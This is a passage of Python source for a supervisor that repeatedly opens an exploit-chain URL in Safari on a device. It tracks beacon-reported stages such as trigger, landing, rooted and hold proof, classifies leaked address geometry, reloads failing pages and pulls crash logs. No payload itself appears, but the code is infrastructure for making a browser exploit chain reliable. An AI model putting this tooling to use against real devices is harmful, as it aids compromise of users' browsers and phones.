                    ps["done_nofake"] += 1
                    ps["nofake_seen"] = True
                elif "err" in txt or "api" in txt:
                    ps["done_other_err"] = True
            elif st == "s1built":
                if ps["s1built_at"] is None:
                    ps["s1built_at"] = now
            elif st == "setup":
                ps["setup"] = True
            elif st in ("hold", "holdend", "final", "sum"):
                ps["held"] = True
        if all(ps["gates"].values()):
            ps["held"] = True

    def _can_fq(self, ps):
        # Same-Safari reload ONLY for an unheld nofake page; never after a
        # trigger/gates/hold and never on a boot/lock mismatch.
        if ps["fq_done"] or ps["fq_fail"]:
            return False
        if ps["held"] or ps["fired"] or ps["gates_failed"]:
            return False
        if all(ps["gates"].values()):
            return False
        if not ps["nofake_seen"]:
            return False
        return True

    async def _pull_crash(self, run_dir):
        bk = self._bk_get()
        if bk is None or not hasattr(bk, "bk_crash_ls"):
            return {"ok": False, "skipped": True, "pulled": []}
        try:
            import pwn_supervisor as sup
            base = (getattr(self, "_crash_baseline_path", "")
                    or getattr(self.cfg, "crash_base", "") or "")
            baseline = sup.crash_names(base) if base else []
            ok, pulled, led = await sup.pull_crash(
                bk, self.cfg, run_dir, baseline=baseline)
            return {"ok": bool(ok), "pulled": list(pulled or []),
                    "lost": list(getattr(led, "lost", []) or []),
                    "new": list(getattr(led, "new", []) or [])}
        except Exception as exc:
            return {"ok": False, "error": repr(exc)[:160], "pulled": []}

    def _boot_since(self, boot):
        """Epoch when this BootSessionID was first seen by recovery."""
        path = os.path.join(self.state_dir, "boot-since.json")
        try:
            with open(path, "r", encoding="utf-8") as fh:
                j = json.load(fh)
        except (OSError, ValueError):
            j = {}
        if isinstance(j, dict) and j.get("session") == boot and \
                j.get("since") is not None:
            try:
                return float(j.get("since"))
            except (TypeError, ValueError):
                pass
        since = float(int(self.now()))
        try:
            os.makedirs(self.state_dir, exist_ok=True)
            tmp = path + ".tmp"
            with open(tmp, "w", encoding="utf-8") as fh:
                json.dump({"session": boot, "since": since,
                           "at": time.strftime("%Y-%m-%dT%H:%M:%SZ",
                                               time.gmtime(since))}, fh)
            os.replace(tmp, path)
        except OSError:
            pass
        return since

    def _latest_fq(self):
        """(epoch, verified) from the newest kind=fq event row, or (None,False)."""
        ep, verified = None, False
        try:
            with open(os.path.join(self.data, "w18-events.jsonl"), "r",
                      encoding="utf-8", errors="replace") as fh:
                for line in fh:
                    try:
                        row = json.loads(line)
                    except ValueError:
                        continue
                    if isinstance(row, dict) and row.get("kind") == "fq":
                        ep = row.get("epoch")
                        v = row.get("verified")
                        if isinstance(v, str):
                            v = v.strip().lower() in ("1", "true", "yes", "on")
                        verified = bool(v)
        except OSError:
            pass
        return ep, verified

    @staticmethod
    def _rows_since_boot(rows, since):
        if not since:
            return list(rows)
        out = []
        for ev in rows:
            ts = ev.get("ts") or ""
            ep = _ts_epoch(ts)
            if ep is None or ep >= since:
                out.append(ev)
        return out

    def _pass_proof(self, rows, run_dir, now, url=""):
        proof_fn = self.deps.get("proof_fn")
        if proof_fn is not None:
            try:
                proof = proof_fn(url, rows)
                if hasattr(proof, "__await__"):
                    return proof
            except Exception as exc:
                return {"ok": False, "error": repr(exc)[:160]}
        eval_result = None
        if bool(_ropt(self.opts, "require_eval", False)) or \
                bool(_ropt(self.opts, "eval", False)):
            sock = _ropt(self.opts, "eval_sock", None) or \
                find_eval_sock(self.data)
            if sock and os.path.exists(sock):
                try:
                    eval_result = hold_eval_socket(sock)
                except Exception as exc:
                    eval_result = {"ok": False, "err": repr(exc)[:160]}
            else:
                eval_result = {"ok": False, "err": "no eval socket"}
        return hold_proof_from_rows(
            rows, run_dir=run_dir, eval_result=eval_result,
            require_eval=bool(_ropt(self.opts, "require_eval", False)),
            now=now)

    @staticmethod
    def _reset_run_state(ps, now):
        """Reset per-document chain state after a reload/self-rescue."""
        for k in ("stages", "counts"):
            ps[k] = [] if k == "stages" else {}
        for k in ("D", "D_A", "D_bad_why", "a_die", "a_die_detail",
                  "stage_class", "stage_bad", "hdprobe", "bad_evidence"):
            ps[k] = [] if k == "bad_evidence" else None
        ps.update({
            "d_zero": False, "d_zero_grace_until": None,
            "d_high": False, "d_bad": False, "hdprobe_seen": False,
            "gates": {"install": False, "selftest": False, "phasec": False},
            "gates_failed": False, "fired": False, "saw_pool": False,
            "nofake_stage": 0, "done_nofake": 0, "nofake_seen": False,
            "fq_done": False, "fq_t": 0.0, "fq_fail": False,
            "fq_nofake_base": 0, "fq_stage_base": 0,
            "s1built_at": None, "setup": False, "done_other_err": False,
            "last_event_t": now, "held": False, "gates_t": None,
            "uc1": None, "pe": None,
        })

    async def _run_pass(self, pass_no, health):
        import pwn_preflight as pf
        import pwn_pagestate as ps_mod
        now0 = self.now()
        self._crash_baseline_path = getattr(self.cfg, "crash_base", "") or ""
        rec = {"pass": pass_no,
               "state": "OPEN", "verdict": "", "url": "", "boot": "",
               "started_at": time.strftime("%Y-%m-%dT%H:%M:%SZ",
                                           time.gmtime(now0)),
               "elapsed_s": 0.0, "stages": [], "counts": {},
               "proof": None, "crash": {}, "detail": "",
               "boot_probe": self.boot_gate_probe,
               "probe": self.boot_gate_probe,
               "probeD": (self.boot_gate_probe or {}).get("D", "")}
        boot = await self._boot_id()
        rec["boot"] = boot
        if self.locked_boot and boot and boot != self.locked_boot:
            rec.update({"verdict": "BOOT_MISMATCH", "state": "BOOT_MISMATCH",
                        "detail": "boot moved %s -> %s"
                                  % (self.locked_boot, boot)})
            return rec
        if not boot:
            rec.update({"verdict": "BOOT_MISMATCH", "state": "BOOT_MISMATCH",
                        "detail": "BootSessionID unreadable"})
            return rec
        stamp = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime(now0))
        base_run = "pass-%d-%s-%d" % (pass_no, stamp, os.getpid())
        run_dir = os.path.join(self.runs, base_run)
        suffix = 1
        while os.path.exists(run_dir):
            suffix += 1
            run_dir = os.path.join(self.runs, "%s-%d" % (base_run, suffix))
        rec["run_dir"] = run_dir
        try:
            os.makedirs(run_dir, exist_ok=True)
        except OSError:
            pass
        boot_since = self._boot_since(boot)
        beacons_path = os.path.join(self.data, "beacons.log")
        global_tail = pf.BeaconTail(beacons_path,
                                    tail_bytes=GLOBAL_BEACON_TAIL_BYTES)
        global_rows = self._rows_since_boot(global_tail.read(), boot_since)

        async def finish_global(proof, why, url=""):
            live = await self._live_chain_check(url or rec.get("url") or "")
            if not live.get("ok"):
                rec["proof"] = proof
                rec["proof_stale"] = live
                rec["state"] = "HOLD_PROOF"
                rec["verdict"] = "PROOF_STALE"
                rec["detail"] = ("global proof stale: %s"
                                 % (live.get("detail") or "no live chain page"))
                self._log("WARN", "PASS %d PROOF_STALE %s -- refusing "
                          "HOLD_OK without live chain page"
                          % (pass_no, rec["detail"]))
                return None
            rec["live_chain"] = live
            rec["proof"] = proof
            ep, ver = self._latest_fq()
            if ep is None:
                ep = rec.get("epoch")
            if ep is None:
                ep = now0
            rec["epoch"] = ep
            rec["verified_fq"] = True
            rec["state"] = "HOLD_PROOF"
            rec["verdict"] = "HOLD_OK"
            rec["detail"] = why
            rec["global_success"] = True
            self._log("RECOVER", "PASS %d HOLD_OK (global chain success, "
                      "level=%s live=%s)"
                      % (pass_no, proof.get("verified_level"),
                         live.get("url") or "ok"))
            self._announce_chain_complete(proof, why)
            return rec

        # Global success recognition BEFORE any device action: a chain that
        # already completed (even from a restored tab / pre-open page) is
        # accepted without driving or rebooting anything, but only with a
        # live chain page still present.
        proof0 = self._pass_proof(global_rows, run_dir, now0)
        if isinstance(proof0, dict) and proof0.get("ok"):
            done0 = await finish_global(proof0, "global chain proof (pre-open)")
            if done0 is not None:
                return done0
        no_pre_open = bool(_ropt(self.opts, "no_pre_open", False))
        if no_pre_open:
            rec["pre_open_bypass_rejected"] = True
            self._log("WARN", "PASS %d --no-pre-open is diagnostic only; "
                      "verified clean start still required" % pass_no)
        clean = await self._clean_start(run_dir)
        rec["clean_start"] = clean
        if not clean.get("verified"):
            verd = clean.get("verdict") or "FQ_FAIL"
            rec.update({"verdict": verd, "state": "CLEAN_START",
                        "epoch": clean.get("epoch"),
                        "detail": clean.get("detail") or verd})
            self._log("WARN", "PASS %d %s %s"
                      % (pass_no, verd, rec["detail"]))
            rec["crash"] = await self._pull_crash(run_dir)
            return rec
        rec["epoch"] = clean.get("epoch")
        rec["verified_fq"] = True
        self._log("RECOVER", "PASS %d FQ-VERIFIED epoch=%s"
                  % (pass_no, rec["epoch"]))
        await self._snapshot_crash(run_dir, "fq")
        if self.pre_open_settle_s > 0:
            await self.sleep(self.pre_open_settle_s)
        # A restored tab may have completed the chain during clean_start.
        evs_pre = global_tail.read()
        if evs_pre:
            global_rows.extend(self._rows_since_boot(evs_pre, boot_since))
        # Only chain proof from the verified clean-start epoch can satisfy
        # the pass; restored-tab beacons emitted while FQ was closing tabs
        # must not turn into a phantom HOLD_OK with no live page.
        ep_floor = rec.get("epoch")
        global_rows = _filter_rows_from_epoch(global_rows, ep_floor)
        proof_pre = self._pass_proof(global_rows, run_dir, self.now())
        if isinstance(proof_pre, dict) and proof_pre.get("ok"):
            done_pre = await finish_global(
                proof_pre, "global chain proof (post-FQ)")
            if done_pre is not None:
                return done_pre
        marker_now = hold_read_marker(self.data)
        if marker_now:
            rec.update({"verdict": "HOLD_MARKER", "state": "HOLD_MARKER",
                        "detail": "valid hold marker appeared after FQ"})
            self._log("ERR", "PASS %d REFUSING open: hold marker exists"
                      % pass_no)
            return rec
        tabchk = await self._single_tab_check()
        rec["single_tab"] = tabchk
        if tabchk.get("telemetry_unavailable"):
            self._log("WARN", "PASS %d single_tab telemetry unavailable "
                      "(advisory; clean_start verified, open-gate IDLE guard "
                      "active)" % pass_no)
        if not tabchk.get("ok", True):
            rec.update({"verdict": "CLEAN_START_BLOCKED", "state": "OPEN",
                        "detail": tabchk.get("detail")
                        or "restored/extra tab present after clean start"})
            self._log("WARN", "PASS %d CLEAN_START_BLOCKED %s"
                      % (pass_no, rec["detail"]))
            return rec
        levers = str(_ropt(self.opts, "levers", "") or
                     _ropt(self.opts, "extra", "") or
                     getattr(self.cfg, "extra", "") or "").strip("&")
        if not levers:
            levers = str(getattr(pf, "DEFAULT_BASE_EXTRA", "") or ""
                         ).strip("&")
        levers = pf.with_arw(levers, getattr(self.cfg, "arw", "")
                             or os.environ.get("W18_ARW") or "")
        _hd_raw = os.environ.get("W18_HDPROBE")
        hdprobe_env = (_hd_raw is None or not str(_hd_raw).strip()
                       or str(_hd_raw).strip().lower()
                       in ("1", "true", "yes", "on"))
        if hdprobe_env:
            levers = (levers + "&hdprobe=1").strip("&")
        url = pf.attach_url(self.attach_base, levers)
        rec["url"] = url
        try:
            import server as _server
            rec["plan"] = _server.chain_plan_from_url(url)
        except Exception:
            rec["plan"] = {}
        self._log("RECOVER", "PASS %d START url=%s boot=%s epoch=%s "
                  "plan=%s" % (pass_no, url, boot, rec.get("epoch"),
                               (rec.get("plan") or {}).get("digest", "")[:12]))
        pt_factory = self.deps.get("page_tracker_factory")
        if pt_factory is None:
            def pt_factory():
                return ps_mod.PageTracker(self.data,
                                          page=getattr(self.cfg, "page", ""))
        try:
            pt = pt_factory()
        except Exception:
            pt = None
        t0 = now0
        open_fn = self.deps.get("open_fn")

        async def open_short(reason):
            if hold_read_marker(self.data):
                return {"ok": False, "verdict": "HOLD_REFUSED",
                        "detail": "valid hold marker before open (%s)"
                                  % reason}
            try:
                if open_fn is not None:
                    r = open_fn(url, run_dir)
                    if hasattr(r, "__await__"):
                        r = await r
                else:
                    r = await self._bk_get().bk_open_url(url, run=run_dir)
            except Exception as exc:
                r = {"ok": False, "verdict": "HID_FAIL",
                     "detail": repr(exc)[:160]}
            return r

        opened = await open_short("initial")
        if not self._open_verified(opened):
            verd = str((opened or {}).get("verdict") or "").upper()
            if not verd.startswith(("NAV_", "HOLD_", "FQ_")):
                verd = "HID_FAIL"
            rec.update({
                "verdict": verd, "state": "OPEN", "elapsed_s": 0.0,
                "open": opened if isinstance(opened, dict) else {},
                "detail": str((opened or {}).get("detail") or "open failed")})
            rec["crash"] = await self._pull_crash(run_dir)
            self._log("WARN", "PASS %d %s %s"
                      % (pass_no, verd, rec["detail"]))
            return rec
        rec["open"] = opened if isinstance(opened, dict) else {"ok": True}
        rec["open_verdict"] = (rec["open"] or {}).get("verdict") or "VERIFIED"
        await self._snapshot_crash(run_dir, "open")
        ps = self._new_pass_state(self.now())
        ps["hdprobe_mode"] = hdprobe_env
        last_state = "OPEN"
        last_boot_check = self.now()
        while True:
            await self.sleep(self.poll_s)
            now = self.now()
            evs = global_tail.read()
            if evs:
                global_rows.extend(self._rows_since_boot(evs, boot_since))
                self._ingest(ps, evs, now)
            # Global success first: never let a reload/D_ZERO/fail-fast abort
            # discard a chain that completed in the log.
            if all(ps["gates"].values()) or any(
                    ev.get("stage") == "pl/phasec" for ev in evs):
                proof = self._pass_proof(
                    _filter_rows_from_epoch(global_rows, ep_floor),
                    run_dir, now, url=url)
                if isinstance(proof, dict) and proof.get("ok"):
                    done = await finish_global(
                        proof, "global chain success", url=url)
                    if done is not None:
                        self._hold_tail = global_tail
                        self._hold_page_pt = pt
                        self._hold_page_base = (
                            int(ps.get("page_gets") or 0),
                            int(ps.get("page_reloads") or 0),
                            int(ps.get("page_opens") or 0),
                            ps.get("page_epoch"))
                    break
            sample = None
            if pt is not None:
                try:
                    sample = pt.sample(now=now)
                    ps["page_gets"] = int(sample.get("page_gets") or 0)
                    ps["page_reloads"] = int(sample.get("reloads") or 0)
                    ps["page_opens"] = int(sample.get("opens") or 0)
                    ps["page_epoch"] = sample.get("epoch")
                except Exception:
                    sample = None
            in_dzero = bool(ps.get("d_zero") or
                            ps.get("d_zero_grace_until"))
            if sample is not None:
                viol = list(sample.get("clean_start_violations") or [])
                if viol:
                    rec["clean_start_violations"] = viol
                    self._log("WARN", "PASS %d restored-load violation "
                              "(continuing; chain success is global)"
                              % pass_no)
                # Phase-aware eval-reload allowance.
                if (ps.get("fq_done") and ps.get("reopen_at") is not None
                        and not ps.get("reopen_locked")):
                    grace_s = float(ps.get("reopen_grace_s") or 3.0)
                    if (ps["page_gets"] > int(ps.get("reopen_base_gets")
                                              or 0)
                            and now - float(ps["reopen_at"]) >= grace_s):
                        ps["reopen_allow_gets"] = max(
                            1, int(ps["page_gets"]))
                        ps["reopen_allow_reloads"] = int(
                            ps["page_reloads"])
                        ps["reopen_locked"] = True
                        self._log("RECOVER", "PASS %d RELOAD-ALLOWANCE "
                                  "locked gets=%d reloads=%d"
                                  % (pass_no, ps["page_gets"],
                                     ps["page_reloads"]))
                allow_gets = int(ps.get("reopen_allow_gets") or 1)
                allow_reloads = int(ps.get("reopen_allow_reloads") or 0)
                reload_now = ((sample.get("reload_after_trigger")
                               and not ps.get("ignore_trigger_reload"))
                              or ps["page_reloads"] > allow_reloads
                              or ps["page_gets"] > allow_gets)
                if reload_now and in_dzero:
                    # A page that reloads during the D_ZERO grace window is
                    # allowed to self-rescue: reset per-document state and
                    # keep watching the same URL (bounded by the grace/timeouts).
                    self._reset_run_state(ps, now)
                    ps["d_zero_reloads"] = max(1, int(ps.get("d_zero_reloads") or 0))
                    ps["reopen_allow_gets"] = max(
                        1, int(ps.get("page_gets") or 0)) + 1
                    ps["reopen_allow_reloads"] = int(
                        ps.get("page_reloads") or 0) + 1
                    self._log("WARN", "PASS %d D_ZERO reload allowed "
                              "(gets=%d reloads=%d)"
                              % (pass_no, ps["page_gets"],
                                 ps["page_reloads"]))
                elif reload_now:
                    max_rr = _recover_reload_retries()
                    can_retry = (not ps.get("held") and not ps.get("fired")
                                 and not ps.get("fq_done")
                                 and not any(ps["gates"].values())
                                 and int(ps.get("recover_reloads") or 0)
                                 < max_rr)
                    if can_retry:
                        ps["recover_reloads"] = int(
                            ps.get("recover_reloads") or 0) + 1
                        self._log(
                            "WARN", "PASS %d acquisition reload tolerated "
                            "(%d/%d) gets=%d reloads=%d%s"
                            % (pass_no, ps["recover_reloads"], max_rr,
                               ps["page_gets"], ps["page_reloads"],
                               " post-trigger"
                               if sample.get("reload_after_trigger") else ""))
                        self._reset_run_state(ps, now)
                        ps["reopen_allow_gets"] = max(
                            1, int(ps.get("page_gets") or 0))
                        ps["reopen_allow_reloads"] = int(
                            ps.get("page_reloads") or 0)
                        ps["reopen_locked"] = True
                        ps["ignore_trigger_reload"] = True
                        ps["last_event_t"] = now
                        continue
                    detail = "page reload/new GET detected"
                    if sample.get("reload_after_trigger"):
                        detail = ("page reload after trigger/landing "
                                  "(gets=%d)" % ps["page_gets"])
                        self._log("WARN", "PASS %d RELOAD after "
                                  "trigger/landing gets=%d"
                                  % (pass_no, ps["page_gets"]))
                    rec.update({"verdict": "RELOAD", "state": "RELOAD",
                                "detail": detail})
                    break
            if now - last_boot_check >= self.boot_check_s:
                last_boot_check = now
                cur_boot = await self._boot_id()
                if self.locked_boot and cur_boot and cur_boot != self.locked_boot:
                    rec.update({"verdict": "BOOT_MISMATCH",
                                "state": "BOOT_MISMATCH",
                                "detail": "boot moved %s -> %s"
                                          % (self.locked_boot, cur_boot)})
                    break
            if all(ps["gates"].values()):
                ps["state"] = "GATES"
                if ps["gates_t"] is None:
                    ps["gates_t"] = now
                    self._log("RECOVER", "PASS %d GATES -> waiting for "
                              "hold proof" % pass_no)
                proof = self._pass_proof(
                    _filter_rows_from_epoch(global_rows, ep_floor),
                    run_dir, now, url=url)
                rec["proof"] = proof
                if isinstance(proof, dict) and proof.get("ok"):
                    done = await finish_global(
                        proof, "global chain success (gates)", url=url)
                    if done is not None:
                        self._hold_tail = global_tail
                        self._hold_page_pt = pt
                        self._hold_page_base = (
                            int(ps.get("page_gets") or 0),
                            int(ps.get("page_reloads") or 0),
                            int(ps.get("page_opens") or 0),
                            ps.get("page_epoch"))
                    break
                if now - ps["gates_t"] >= self.proof_timeout_s:
                    rec.update({"verdict": "PROOF_FAIL",
                                "state": "HOLD_PROOF",
                                "detail": "hold proof incomplete: " + ",".join(
                                    (proof or {}).get("missing") or [])})
                    self._log("WARN", "PASS %d PROOF_FAIL missing=%s"
                              % (pass_no,
                                 ",".join((proof or {}).get("missing") or [])))
                    break
                if ps["state"] != last_state:
                    last_state = ps["state"]
                    self._write_state(self._state_doc(
                        ps["state"], "", url=url, boot=boot,
                        pass_no=pass_no))
                continue
            if ps["d_zero"]:
                if ps.get("d_zero_grace_until") is None:
                    ps["d_zero_at"] = now
                    ps["d_zero_grace_until"] = now + self.d_zero_grace_s
                    self._log("WARN", "PASS %d D_ZERO grace %.0fs (same URL; "
                              "watching for self-rescue/success)"
                              % (pass_no, self.d_zero_grace_s))
                if now < float(ps.get("d_zero_grace_until") or 0):
                    # keep watching; still bounded by the pass timeouts below
                    pass
                elif int(ps.get("d_zero_reloads") or 0) < self.d_zero_reloads:
                    base_gets = int(ps.get("page_gets") or 0)
                    base_reloads = int(ps.get("page_reloads") or 0)
                    ps["d_zero_reloads"] = int(ps.get("d_zero_reloads") or 0) + 1
                    ps["d_zero_reopened"] = True
                    ps["d_zero"] = False
                    ps["d_zero_grace_until"] = None
                    self._log("RECOVER", "PASS %d D_ZERO grace expired -> "
                              "reload/retry same URL (attempt %d/%d)"
                              % (pass_no, ps["d_zero_reloads"],
                                 self.d_zero_reloads))
                    bk_obj = self._bk_get()
                    rf = (getattr(bk_obj, "bk_reload_page", None)
                          if open_fn is None else None)
                    reopened = None
                    if callable(rf):
                        try:
                            reopened = rf()
                            if hasattr(reopened, "__await__"):
                                reopened = await reopened
                        except Exception as exc:
                            reopened = {"ok": False,
                                        "detail": repr(exc)[:160]}
                    if not (isinstance(reopened, dict) and reopened.get("ok")):
                        reopened = await open_short("d-zero-same-url-retry")
                    ok_reopen = (bool(reopened.get("ok")) if callable(rf)
                                 else self._open_verified(reopened))
                    if callable(rf) and not ok_reopen:
                        reopened = await open_short("d-zero-same-url-retry")
                        ok_reopen = self._open_verified(reopened)
                    if not ok_reopen:
                        rec.update({"verdict": "D_ZERO", "state": "POOL2",
                                    "detail": "D=0x0 and same-URL retry "
                                              "failed"})
                        break
                    self._reset_run_state(ps, self.now())
                    ps["reopen_allow_gets"] = max(1, base_gets) + 2
                    ps["reopen_allow_reloads"] = base_reloads + 2
                    ps["reopen_at"] = self.now()
                    ps["reopen_base_gets"] = base_gets
                    ps["reopen_grace_s"] = 3.0
                    ps["reopen_locked"] = False
                    # Keep the dead-landing state until a nonzero D or a
                    # successful chain arrives; a second grace bounds the
                    # retry and ends as D_ZERO if nothing self-rescues.
                    ps["d_zero"] = True
                    ps["d_zero_grace_until"] = None
                    continue
                else:
                    rec.update({"verdict": "D_ZERO", "state": "POOL2",
                                "detail": "D=0x0 dead landing after "
                                          "grace/reload"})
                    self._log("WARN", "PASS %d D_ZERO after grace/reload"
                              % pass_no)
                    break
            if ps.get("hdprobe_seen"):
                hp = ps.get("hdprobe") or {}
                rec.update({"verdict": "D_HIGH_PROBE", "state": "LANDING",
                            "detail": "high-D a1 probe Wel=%s nt=%s ctor=%s "
                                      "rooted=%s" % (hp.get("Wel"),
                                                     hp.get("nt"),
                                                     hp.get("ctor"),
                                                     hp.get("rooted"))})
                self._log("RECOVER", "PASS %d D_HIGH_PROBE %s"
                          % (pass_no, json.dumps(hp, sort_keys=True)[:400]))
                break
            if ps.get("a_die") and not all(ps["gates"].values()):
                ad = ps.get("a_die_detail") or {}
                detail = "a-phase died: %s" % ps.get("a_die")
                if ad:
                    detail += " " + json.dumps(ad, sort_keys=True)[:400]
                rec.update({"verdict": "A_PHASE_DIE", "state": "LANDING",
                            "detail": detail})
                self._log("WARN", "PASS %d A_PHASE_DIE %s"
                          % (pass_no, detail[:300]))
                break
            if ps["gates_failed"]:
                rec.update({"verdict": "GATE_FAIL", "state": "GATES"})
                break
            if ps.get("d_high") and not ps.get("hdprobe_mode"):
                rec.update({"verdict": "D_HIGH", "state": "POOL2",
                            "detail": "D=%s abnormal high address"
                                      % ps.get("D")})
                self._log("WARN", "PASS %d D_HIGH D=%s"
                          % (pass_no, ps.get("D")))
                break
            if ps.get("d_bad"):
                why = ps.get("D_bad_why")
                rec.update({"verdict": "D_BAD", "state": "POOL2",
                            "detail": "D=%s bad geometry A=%s%s"
                                      % (ps.get("D"), ps.get("D_A") or "?",
                                         (" why=%s" % why) if why else "")})
                self._log("WARN", "PASS %d D_BAD D=%s A=%s"
                          % (pass_no, ps.get("D"), ps.get("D_A") or "?"))
                break
            if ps.get("stage_bad") and not ps.get("held"):
                rec.update({"verdict": "STAGE_BAD", "state": "STAGE",
                            "detail": "uc1/pe boot class %s (uc1=%s pe=%s)"
                                      % (ps["stage_bad"], ps.get("uc1"),
                                         ps.get("pe"))})
                self._log("WARN", "PASS %d STAGE_BAD class=%s uc1=%s pe=%s"
                          % (pass_no, ps["stage_bad"], ps.get("uc1"),
                             ps.get("pe")))
                break
            new_nofake = False
            if ps["fq_done"]:
                if (ps["done_nofake"] > ps["fq_nofake_base"]
                        or ps["nofake_stage"] > ps["fq_stage_base"]):
                    rec.update({"verdict": "RESTORE_NOFAKE",
                                "state": "POOL2",
                                "detail": "second load nofake after FQ"})
                    break
            elif ps["nofake_seen"]:
                new_nofake = True
            if new_nofake:
                if not self._can_fq(ps):
                    rec.update({"verdict": "FQ_BLOCKED", "state": "NOFAKE",
                                "detail": "nofake on held/GOOD page; not "
                                          "reloading"})
                    break
                if hold_read_marker(self.data):
                    rec.update({"verdict": "FQ_BLOCKED", "state": "NOFAKE",
                                "detail": "valid hold marker exists; never "
                                          "FQ/reload a held page"})
                    break
                ps["state"] = "NOFAKE"
                self._write_state(self._state_doc(
                    "NOFAKE", "", url=url, boot=boot, pass_no=pass_no))
                self._log("RECOVER", "PASS %d first-load nofake -> "
                          "same-Safari reload same URL (no FQ)" % pass_no)
                ps["state"] = "FQ_RESTORE"
                base_gets = int(ps.get("page_gets") or 0)
                base_reloads = int(ps.get("page_reloads") or 0)
                bk_obj = self._bk_get()
                rf = (getattr(bk_obj, "bk_reload_page", None)
                      if open_fn is None else None)
                if callable(rf):
                    try:
                        reopened = rf()
                        if hasattr(reopened, "__await__"):
                            reopened = await reopened
                    except Exception as exc:
                        reopened = {"ok": False, "detail": repr(exc)[:160]}
                else:
                    reopened = await open_short("nofake-same-safari-reopen")
                if not isinstance(reopened, dict):
                    reopened = {"ok": bool(reopened)}
                if callable(rf) and not reopened.get("ok"):
                    self._log("WARN", "PASS %d eval reload failed (%s); "
                              "trying HID reopen same URL"
                              % (pass_no, reopened.get("detail") or "?"))
                    reopened = await open_short("nofake-same-safari-reopen")
                    if self._open_verified(reopened):
                        reopened = dict(reopened)
                        reopened["ok"] = True
                        reopened["mode"] = "hid-reopen-fallback"
                elif callable(rf) and reopened.get("ok"):
                    for _i in range(20):
                        await self.sleep(0.5)
                        if pt is None:
                            break
                        try:
                            smp = pt.sample(now=self.now())
                            if (int(smp.get("page_gets") or 0) > base_gets
                                    or int(smp.get("reloads") or 0)
                                    > base_reloads):
                                break
                        except Exception:
                            break
                ok_reopen = bool(reopened.get("ok")) if callable(rf) else \
                    self._open_verified(reopened)
                if not ok_reopen:
                    verd = str((reopened or {}).get("verdict") or "")
                    if not verd.startswith(("NAV_", "HOLD_", "FQ_")):
                        verd = "FQ_FAIL"
                    rec.update({"verdict": verd, "state": "FQ_RESTORE",
                                "detail": str((reopened or {}).get("detail")
                                              or "same-Safari reload failed"),
                                "fq_reopen": reopened if isinstance(
                                    reopened, dict) else {}})
                    self._log("WARN", "PASS %d same-Safari nofake reload "
                              "failed %s" % (pass_no, verd))
                    break
                rec["fq_reopen"] = (reopened if isinstance(reopened, dict)
                                    else {"ok": True})
                rec["nofake_reopen"] = True
                rec["fq_order"] = ["same_safari_reload"]
                rec["fq_restore"] = {
                    "explicit_reopen": True, "same_safari": True,
                    "eval_reload": bool(callable(rf)),
                    "order": rec["fq_order"]}
                ps["fq_done"] = True
                ps["fq_t"] = self.now()
                ps["fq_nofake_base"] = ps["done_nofake"]
                ps["fq_stage_base"] = ps["nofake_stage"]
                ps["reopen_allow_gets"] = max(1, base_gets) + 2
                ps["reopen_allow_reloads"] = base_reloads + 2
                ps["reopen_at"] = self.now()
                ps["reopen_base_gets"] = base_gets
                try:
                    ps["reopen_grace_s"] = max(
                        0.0, float(os.environ.get("W18_REOPEN_GRACE_S")
                                   or 3.0))
                except (TypeError, ValueError):
                    ps["reopen_grace_s"] = 3.0
                ps["reopen_locked"] = False
                ps["state"] = "POOL2"
            if (ps["s1built_at"] is not None and not ps["setup"]
                    and not ps["saw_pool"]
                    and now - ps["s1built_at"] >= max(
                        self.early_death_s, self.s1built_pool_grace_s)):
                rec.update({"verdict": "EARLY_DEATH", "state": "POOL1",
                            "detail": "s1built without setup before pool"})
                break
            if ps["done_other_err"] and not ps["fired"]:
                rec.update({"verdict": "EARLY_DEATH", "state": "POOL1",
                            "detail": "done error before trigger"})
                break
            el = now - t0
            if ps["fq_done"]:
                if now - ps["fq_t"] > self.restore_s:
                    rec.update({"verdict": "RESTORE_TIMEOUT",
                                "state": "POOL2"})
                    break
            elif not ps.get("d_zero"):
                if (not ps["saw_pool"] and not ps["nofake_seen"]
                        and el > self.no_pool_s):
                    rec.update({"verdict": "NO_POOL", "state": "POOL1"})
                    break
                if el > self.load1_s:
                    rec.update({"verdict": "LOAD1_TIMEOUT",
                                "state": "POOL1"})
                    break
            if ps["fired"] and el > self.fired_s:
                rec.update({"verdict": "FIRED_TIMEOUT", "state": "POOL2"})
                break
            if (self.no_progress_s > 0
                    and now - ps["last_event_t"] > self.no_progress_s):
                rec.update({"verdict": "NO_PROGRESS", "state": ps["state"]})
                break
            if el > self.pass_timeout_s:
                rec.update({"verdict": "PASS_TIMEOUT", "state": ps["state"]})
                break
            if not ps["fq_done"] and ps["saw_pool"]:
                ps["state"] = "POOL1"
            elif ps["fq_done"]:
                ps["state"] = "POOL2"
            if ps["state"] != last_state:
                last_state = ps["state"]
                self._write_state(self._state_doc(
                    ps["state"], "", url=url, boot=boot,
                    pass_no=pass_no))
        rec["elapsed_s"] = round(self.now() - t0, 3)
        rec["stages"] = list(ps["stages"])
        rec["counts"] = dict(ps["counts"])
        rec["D"] = ps.get("D") or ""
        rec["D_A"] = ps.get("D_A") or ""
        rec["bad_evidence"] = list(ps.get("bad_evidence") or [])
        rec["stage_probe"] = {"uc1": ps.get("uc1"), "pe": ps.get("pe"),
                              "class": ps.get("stage_class") or ""}
        rec["state"] = rec.get("state") or ps["state"]
        rec["crash"] = await self._pull_crash(run_dir)
        if rec["verdict"] != "HOLD_OK":
            rec["anomaly_dir"] = self._write_anomaly(
                rec, global_rows, self.lock_state, health)
            if rec["verdict"] == "BOOT_DEGRADED":
                self._write_state(self._state_doc(
                    "BOOT_DEGRADED", "BOOT_DEGRADED",
                    exit_code=EXIT_BOOT_GATE_STOP, **_rec_extra(rec)))
        self._log("RECOVER", "PASS %d END verdict=%s probeD=%s "
                  "elapsed=%.1fs"
                  % (pass_no, rec["verdict"],
                     rec.get("probeD") or "none", rec["elapsed_s"]))
        return rec

    # ---- per-boot full-roll landing geometry stats + reroll rule ----------
    def _geometry_stats_path(self):
        return os.path.join(self.state_dir, "boot-geometry.json")

    @staticmethod
    def _geometry_class(d, a):
        dv = _hex_int(d)
        if dv is None:
            return None
        if dv == 0:
            return "d_zero"
        if dv >= 0x200000000:
            return "d_high"
        if dv < 0x100000000 or dv >= 0x1000000000000:
            return "d_bad"
        av = _hex_int(a)
        if av is not None and abs(dv - av) < D_OVERLAP_MARGIN:
            return "d_bad"
        if av is not None and dv <= av:
            return "d_le_a"
        return "normal"

    @staticmethod
    def _geo_boot():
        return {"landings": 0, "normal": 0, "d_zero": 0, "d_high": 0,
                "d_le_a": 0, "d_bad": 0, "low": 0, "hold_ok": 0,
